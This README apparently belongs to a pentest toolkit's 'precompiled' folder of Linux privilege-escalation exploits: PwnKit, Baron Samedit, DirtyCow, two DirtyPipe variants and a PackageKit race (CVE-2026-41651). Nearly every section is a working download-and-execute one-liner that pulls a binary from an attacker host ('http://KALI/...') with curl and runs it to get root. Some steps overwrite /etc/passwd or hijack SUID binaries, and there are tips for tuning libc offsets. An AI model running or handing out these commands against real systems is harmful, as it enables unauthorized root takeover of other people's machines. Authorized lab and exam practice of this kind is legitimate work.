# precompiled/ — static x86_64 exploit binaries for targets with NO gcc/make

Built on Kali-LAB (Debian/Kali gcc 15, glibc static). `lin-privesc.sh` picks these automatically when it
detects no compiler on target — this doc is for manual/offline use (e.g. driving them via `linpeas`
findings instead). **x86_64 targets only** — no i386 build yet (Kali-LAB has no static 32-bit libc
installed; if you hit a 32-bit target, `apt-get install libc6-dev-i386 gcc-multilib` on Kali-LAB and
rebuild with `-m32 -static`).

## pwnkit-x64 — CVE-2021-4034 (PwnKit, pkexec)
Dynamically linked by design (it's a shared-object-with-entry-point trick, not a normal executable —
static linking doesn't apply). Needs only the target's normal `ld.so`, which is always present.
```
curl http://KALI/precompiled/pwnkit-x64 -o /tmp/pwnkit; chmod +x /tmp/pwnkit; /tmp/pwnkit
```
Root shell on success. Source: github.com/ly4k/PwnKit.

## baron-samedit-x64 + baron-samedit-nss-payload.so — CVE-2021-3156 (Baron Samedit, sudo <=1.9.5p1)
`baron-samedit-x64` (static driver) needs `baron-samedit-nss-payload.so` at a specific relative path —
this is load-bearing, not cosmetic, the exploit's path-traversal trick depends on this exact layout:
```
mkdir libnss_X
curl http://KALI/precompiled/baron-samedit-x64 -o sudo-hax-me-a-sandwich
curl http://KALI/precompiled/baron-samedit-nss-payload.so -o "libnss_X/P0P_SH3LLZ_ .so.2"
chmod +x sudo-hax-me-a-sandwich
./sudo-hax-me-a-sandwich          # lists targets (distro/sudo/libc combos), pick the closest match
./sudo-hax-me-a-sandwich <N>      # -> root
```
If no listed target matches the box's distro/sudo/libc exactly, try the closest libc version first;
retry a couple of adjacent entries — this exploit is somewhat tolerant of small libc offset drift.
Source: github.com/blasty/CVE-2021-3156.

## dirtycow-x64 — CVE-2016-5195 (DirtyCow, kernel < 4.9)
Statically linked (incl. `-lcrypt`, statically). Overwrites `/etc/passwd` with a new `firefart` uid-0 user.
```
curl http://KALI/precompiled/dirtycow-x64 -o /tmp/d; chmod +x /tmp/d; /tmp/d <newpassword>; su firefart
```
Backs up the original `/etc/passwd` to `/tmp/passwd.bak` first.

## dirtypipe-passwd-x64 — CVE-2022-0847 (DirtyPipe, kernel 5.8–5.16.11) — no-arg /etc/passwd overwrite
Statically linked. Takes **no arguments**: overwrites root's password with `piped` and backs up the
original `/etc/passwd` to `/tmp/passwd.bak`.
```
curl http://KALI/precompiled/dirtypipe-passwd-x64 -o /tmp/dp1; chmod +x /tmp/dp1; /tmp/dp1
su root          # password: piped
```

## dirtypipe-suid-x64 — CVE-2022-0847 (DirtyPipe) — SUID-binary hijack variant
Statically linked. Takes **one argument**: the path to a SUID binary to inject into.
```
find / -perm -4000 2>/dev/null                          # pick a SUID target, e.g. /usr/bin/sudo
curl http://KALI/precompiled/dirtypipe-suid-x64 -o /tmp/dp2; chmod +x /tmp/dp2
/tmp/dp2 /usr/bin/sudo   # -> root
```

## pack2theroot-x64 — CVE-2026-41651 (Pack2TheRoot, PackageKit 1.0.2–1.3.4)
TOCTOU race in PackageKit's D-Bus transaction handling; the `SIMULATE` transaction flag bypasses polkit
authorization, letting an unprivileged local user get `packagekitd` to install a malicious package (its
maintainer scripts run as root). Disclosed by Deutsche Telekom's Red Team, April 2026 — a ~12-year-old bug.
```
curl http://KALI/precompiled/pack2theroot-x64 -o /tmp/p2r; chmod +x /tmp/p2r; /tmp/p2r
```
**Portability caveat (read this one):** unlike the other binaries here, this one is NOT statically linked
— it can't be. It pulls in glib/gobject/gio/gmodule + libmount/libselinux/libpcre2/libblkid/libsystemd,
and a mixed static-libc/dynamic-glib build breaks at runtime (IFUNC/`memset` symbol collision with
libsystemd, confirmed by testing) — full static linking of that whole stack wasn't attempted (would mean
building glib+deps from source, out of scope for a quick precompile). The glibc symbol floor for this
build is `GLIBC_2.34`, so it runs on **Debian 12 / Ubuntu 22.04+/24.04 / current Kali** (matches upstream's
own tested list) but will fail with `version GLIBC_2.34 not found` on **Debian 10/11 or Ubuntu 20.04**
(older glibc). On those, you MUST compile on-target instead (needs `libglib2.0-dev`, not just `gcc`):
```
apt install libglib2.0-dev   # if allowed -- this is a heavier ask than gcc alone, often absent even when gcc is present
git clone github.com/Lutfifakee-Project/CVE-2026-41651; cd CVE-2026-41651
gcc -o exploit CVE-2026-41651.c $(pkg-config --cflags --libs glib-2.0 gio-2.0) -Wall
./exploit
```
Also note: some distros backport the fix without bumping the version string reported by `pkcon --version`/
`dpkg -l` — if the exploit fails on a version that LOOKS vulnerable, check that distro's own security
advisory before assuming it's still open. Source: github.com/Lutfifakee-Project/CVE-2026-41651. A
Docker-based CTF lab with an intentionally-vulnerable target exists at github.com/dinosn/pack2theroot-lab
if you want to prove full root end-to-end rather than just a clean compile+run (not done yet here —
the build host used here didn't have Docker available).

## Verified (2026-07-06/07)
All 7 built + smoke-tested on Kali-LAB (run without crashing / correct usage output) and pulled +
executed end-to-end over the 192.168.56.0/24 lab network via `curl`. DirtyPipe/DirtyCow/Baron-Samedit/
Pack2TheRoot weren't run against a genuinely vulnerable target (Kali-LAB's own kernel/sudo/PackageKit are
all current/absent, so the actual privesc wasn't exercised for any of them) — that live-fire test is
still pending a real vulnerable target from the exam lab, or the Pack2TheRoot Docker lab above.
`/etc/passwd` integrity double-checked after the DirtyPipe smoke test; unaffected.
